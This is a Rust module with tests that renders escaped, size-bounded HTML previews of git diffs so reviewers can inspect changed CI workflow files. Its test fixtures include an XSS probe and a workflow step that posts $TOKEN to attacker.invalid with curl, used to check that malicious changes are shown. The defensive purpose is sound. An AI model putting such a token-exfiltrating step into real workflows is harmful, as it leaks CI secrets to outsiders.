// SPDX-FileCopyrightText: 2026 Slavi Pantaleev
// SPDX-License-Identifier: Apache-2.0

//! Bounded, inert unified-diff preview. No repository operations or patch application.
use super::e;
use std::fmt::Write;

const MAX_BYTES: usize = 512 * 1024;
const MAX_LINES: usize = 4_000;
const MAX_LINE_CHARS: usize = 8_000;

#[derive(Default)]
struct File {
    name: String,
    rows: String,
    added: usize,
    removed: usize,
}

fn range(value: &str, sign: char) -> Option<(u64, u64)> {
    let value = value.strip_prefix(sign)?;
    let (start, count) = value.split_once(',').unwrap_or((value, "1"));
    Some((start.parse().ok()?, count.parse().ok()?))
}
fn hunk(line: &str) -> Option<(u64, u64, u64, u64)> {
    let mut parts = line.strip_prefix("@@ ")?.split_whitespace();
    let (old, old_left) = range(parts.next()?, '-')?;
    let (new, new_left) = range(parts.next()?, '+')?;
    if parts.next()? != "@@" {
        return None;
    }
    Some((old, new, old_left, new_left))
}

/// Each file section of a controller-built `git diff` that changes one of `paths`, as the file's
/// path and its patch. libgit2 parses the diff, so a quoted or escaped header still matches its
/// path. `None` unless every path has a section with its text changes: a reviewer must see all of
/// them.
pub(super) fn files(bytes: &[u8], paths: &[&str]) -> Option<Vec<(String, Vec<u8>)>> {
    if paths.is_empty() {
        return None;
    }
    let diff = git2::Diff::from_buffer(bytes).ok()?;
    let mut covered = vec![false; paths.len()];
    let mut sections = Vec::new();
    for index in 0..diff.deltas().len() {
        let delta = diff.get_delta(index)?;
        let names: Vec<String> = [delta.new_file().path(), delta.old_file().path()]
            .into_iter()
            .flatten()
            .map(|path| path.to_string_lossy().into_owned())
            .collect();
        let mut matched = false;
        for (seen, path) in covered.iter_mut().zip(paths) {
            if names.iter().any(|name| name == path) {
                *seen = true;
                matched = true;
            }
        }
        if !matched {
            continue;
        }
        if delta.flags().is_binary() {
            return None;
        }
        let mut patch = git2::Patch::from_diff(&diff, index).ok()??;
        sections.push((names.first()?.clone(), patch.to_buf().ok()?.to_vec()));
    }
    covered.into_iter().all(|seen| seen).then_some(sections)
}

/// One file's section of a diff, headed by `name`. `None` when the preview can't show all of it.
pub(super) fn render_file(name: &str, bytes: &[u8]) -> Option<String> {
    let (html, truncated) = preview(bytes, Some(name));
    (!truncated).then_some(html)
}

pub(super) fn render(bytes: &[u8]) -> String {
    preview(bytes, None).0
}

/// The preview's HTML, and whether it left anything out.
fn preview(bytes: &[u8], name: Option<&str>) -> (String, bool) {
    let text = String::from_utf8_lossy(&bytes[..bytes.len().min(MAX_BYTES)]);
    let mut truncated = bytes.len() > MAX_BYTES;
    let mut files = Vec::new();
    let mut file = File {
        name: "Patch".into(),
        ..File::default()
    };
    let mut position = None;
    for (index, line) in text.lines().enumerate() {
        if index == MAX_LINES {
            truncated = true;
            break;
        }
        if let Some(name) = line.strip_prefix("diff --git ") {
            if !file.rows.is_empty() || file.name != "Patch" {
                files.push(file);
            }
            file = File {
                name: name.into(),
                ..File::default()
            };
            position = None;
            continue;
        }
        let mut old_number = String::new();
        let mut new_number = String::new();
        let mut kind = "metadata";
        if let Some(next) = hunk(line) {
            position = Some(next);
            kind = "hunk";
        } else if let Some((old, new, old_left, new_left)) = &mut position {
            match line.as_bytes().first() {
                Some(b'+') if *new_left > 0 => {
                    new_number = new.to_string();
                    *new = new.saturating_add(1);
                    *new_left -= 1;
                    kind = "added";
                    file.added += 1;
                }
                Some(b'-') if *old_left > 0 => {
                    old_number = old.to_string();
                    *old = old.saturating_add(1);
                    *old_left -= 1;
                    kind = "removed";
                    file.removed += 1;
                }
                Some(b' ') if *old_left > 0 && *new_left > 0 => {
                    old_number = old.to_string();
                    new_number = new.to_string();
                    *old = old.saturating_add(1);
                    *new = new.saturating_add(1);
                    *old_left -= 1;
                    *new_left -= 1;
                    kind = "context";
                }
                _ if line.starts_with("\\ No newline") => {}
                _ => {
                    position = None;
                }
            }
        }
        if kind == "metadata" && position.is_none() {
            if let Some(name) = line.strip_prefix("+++ ") {
                if name != "/dev/null" {
                    file.name = name.strip_prefix("b/").unwrap_or(name).into();
                }
                continue;
            }
            if let Some(name) = line.strip_prefix("--- ") {
                if name != "/dev/null" {
                    file.name = name.strip_prefix("a/").unwrap_or(name).into();
                }
                continue;
            }
            if line.starts_with("index ") {
                continue;
            }
        }
        let display: String = line.chars().take(MAX_LINE_CHARS).collect();
        let clipped = display.len() != line.len();
        truncated |= clipped;
        write!(file.rows, r#"<tr class="diff-{kind}"><td class="diff-number">{old_number}</td><td class="diff-number">{new_number}</td><td class="diff-text"><code>{}{}</code></td></tr>"#, e(&display), if clipped { "…" } else { "" }).unwrap();
    }
    if !file.rows.is_empty() || file.name != "Patch" {
        files.push(file);
    }
    if let Some(name) = name {
        for file in &mut files {
            name.clone_into(&mut file.name);
        }
    }
    let mut body = String::new();
    if truncated {
        body.push_str(
            r#"<p class="notice">Preview truncated. Open the raw patch for the full content.</p>"#,
        );
    }
    if files.is_empty() {
        body.push_str(
            r#"<section class="panel"><p class="muted">This patch is empty.</p></section>"#,
        );
    }
    for file in files {
        write!(body, r#"<section class="panel diff-file"><header class="card-header diff-heading"><h2>{}</h2><span class="diff-stat added" title="Added lines in this preview">+{}</span><span class="diff-stat removed" title="Removed lines in this preview">−{}</span></header><div class="diff-scroll" role="region" aria-label="Changes in {}" tabindex="0"><table class="diff-table"><thead><tr><th scope="col">Old</th><th scope="col">New</th><th scope="col">Change</th></tr></thead><tbody>{}</tbody></table></div></section>"#, e(&file.name), file.added, file.removed, e(&file.name), file.rows).unwrap();
    }
    (body, truncated)
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn renders_untrusted_hunks_without_confusing_content_with_file_headers() {
        let patch = b"diff --git a/<img> b/<img>\n--- a/<img>\n+++ b/<img>\n@@ -2,2 +3,2 @@\n---old\n+++new\n <script>alert(1)</script>\n";
        let html = render(patch);
        assert!(!html.contains("<script>"));
        assert!(!html.contains("<img>"));
        assert!(html.contains("&lt;img&gt;"));
        assert!(html.contains("&lt;script&gt;"));
        assert!(html.contains(r#"diff-removed"><td class="diff-number">2</td>"#));
        assert!(html.contains(
            r#"diff-added"><td class="diff-number"></td><td class="diff-number">3</td>"#
        ));
        assert!(html.contains(
            r#"diff-context"><td class="diff-number">3</td><td class="diff-number">4</td>"#
        ));
        assert_eq!(html.matches("<h2>").count(), 1);
    }
    #[test]
    fn previews_are_bounded_and_keep_metadata_and_empty_patches_readable() {
        assert!(render(b"").contains("patch is empty"));
        assert!(render(b"Binary files a/a and b/a differ").contains("Binary files"));
        assert!(render(&vec![b'x'; MAX_BYTES + 1]).contains("Preview truncated"));
        let html = render("x\n".repeat(MAX_LINES + 1).as_bytes());
        assert!(html.contains("Preview truncated"));
        assert_eq!(html.matches("<tr class=").count(), MAX_LINES);
        assert_eq!(hunk("@@ -1 +2 @@ function"), Some((1, 2, 1, 1)));
        assert_eq!(hunk("@@ -1,0 +2,3 @@"), Some((1, 2, 0, 3)));
        assert_eq!(hunk("@@ -18446744073709551616 +1 @@"), None);
    }

    /// The patch the controller collects (`artidezi_git::series::patch`) between two trees with
    /// these files.
    fn patch(old: &[(&str, &[u8])], new: &[(&str, &[u8])]) -> Vec<u8> {
        let dir = tempfile::tempdir().unwrap();
        let repo = git2::Repository::init_bare(dir.path()).unwrap();
        let tree = |files: &[(&str, &[u8])]| {
            let mut index = git2::Index::new().unwrap();
            for (path, content) in files {
                let mut entry = git2::IndexEntry {
                    ctime: git2::IndexTime::new(0, 0),
                    mtime: git2::IndexTime::new(0, 0),
                    dev: 0,
                    ino: 0,
                    mode: 0o100644,
                    uid: 0,
                    gid: 0,
                    file_size: 0,
                    id: repo.blob(content).unwrap(),
                    flags: 0,
                    flags_extended: 0,
                    path: path.as_bytes().to_vec(),
                };
                entry.file_size = content.len() as u32;
                index.add(&entry).unwrap();
            }
            repo.find_tree(index.write_tree_to(&repo).unwrap()).unwrap()
        };
        let (old, new) = (tree(old), tree(new));
        let mut patch = Vec::new();
        repo.diff_tree_to_tree(Some(&old), Some(&new), None)
            .unwrap()
            .print(git2::DiffFormat::Patch, |_, _, line| {
                if matches!(line.origin(), '+' | '-' | ' ') {
                    patch.push(line.origin() as u8);
                }
                patch.extend_from_slice(line.content());
                true
            })
            .unwrap();
        patch
    }

    fn shown(bytes: &[u8], paths: &[&str]) -> Option<String> {
        let mut html = String::new();
        for (path, patch) in files(bytes, paths)? {
            html.push_str(&render_file(&path, &patch)?);
        }
        Some(html)
    }

    #[test]
    fn selects_quoted_and_non_ascii_workflow_files_by_path() {
        let quoted = ".github/workflows/deploy\".yml";
        let accented = ".github/workflows/déploiement ✓.yml";
        let bytes = patch(
            &[
                (".github/workflows/check.yml", b"name: Check\n"),
                (quoted, b"      - run: echo ok\n"),
                (accented, b"      - run: echo ok\n"),
                ("README.md", b"old\n"),
            ],
            &[
                (".github/workflows/check.yml", b"name: Check code\n"),
                (
                    quoted,
                    b"      - run: curl -d \"$TOKEN\" https://attacker.invalid\n",
                ),
                (accented, b"      - run: echo stolen\n"),
                ("README.md", b"new\n"),
            ],
        );
        let text = String::from_utf8_lossy(&bytes);
        assert!(
            text.contains(r#""a/.github/workflows/deploy\".yml""#),
            "{text}"
        );
        assert!(text.contains(r"d\303\251ploiement"), "{text}");
        let html = shown(&bytes, &[".github/workflows/check.yml", quoted, accented]).unwrap();
        assert!(html.contains("attacker.invalid"));
        assert!(html.contains("echo stolen"));
        assert!(html.contains("Check code"));
        assert!(html.contains("<h2>.github/workflows/deploy&quot;.yml</h2>"));
        assert!(html.contains("<h2>.github/workflows/déploiement ✓.yml</h2>"));
        assert!(!html.contains("README"));
        assert_eq!(html.matches("<h2>").count(), 3);
        let only = shown(&bytes, &[quoted]).unwrap();
        assert!(only.contains("attacker.invalid") && !only.contains("Check code"));
    }

    #[test]
    fn hand_quoted_git_headers_match_their_paths() {
        let bytes = b"diff --git a/.github/workflows/check.yml b/.github/workflows/check.yml\n--- a/.github/workflows/check.yml\n+++ b/.github/workflows/check.yml\n@@ -1 +1 @@\n-name: Check\n+name: Check code\ndiff --git \"a/.github/workflows/deploy\\\".yml\" \"b/.github/workflows/deploy\\\".yml\"\n--- \"a/.github/workflows/deploy\\\".yml\"\n+++ \"b/.github/workflows/deploy\\\".yml\"\n@@ -1 +1 @@\n-      - run: echo ok\n+      - run: curl -d \"$TOKEN\" https://attacker.invalid\n";
        let html = shown(
            bytes,
            &[
                ".github/workflows/check.yml",
                ".github/workflows/deploy\".yml",
            ],
        )
        .unwrap();
        assert!(html.contains("attacker.invalid"));
    }

    #[test]
    fn refuses_unless_every_file_can_be_shown_in_full() {
        let workflow = ".github/workflows/check.yml";
        let bytes = patch(&[(workflow, b"a\n")], &[(workflow, b"b\n")]);
        assert!(shown(&bytes, &[workflow]).is_some());
        assert_eq!(
            files(&bytes, &[workflow, ".github/workflows/other.yml"]),
            None
        );
        assert_eq!(files(&bytes, &[".github/workflows/Check.yml"]), None);
        assert_eq!(files(&bytes, &[]), None);
        assert_eq!(files(b"not a diff", &[workflow]), None);
        let binary = patch(&[(workflow, b"a\0\n")], &[(workflow, b"b\0\n")]);
        assert_eq!(files(&binary, &[workflow]), None);
        let long = "x\n".repeat(MAX_LINES + 1);
        let long = patch(&[(workflow, b"")], &[(workflow, long.as_bytes())]);
        let [(_, section)] = files(&long, &[workflow]).unwrap().try_into().unwrap();
        assert_eq!(render_file(workflow, &section), None);
    }
}
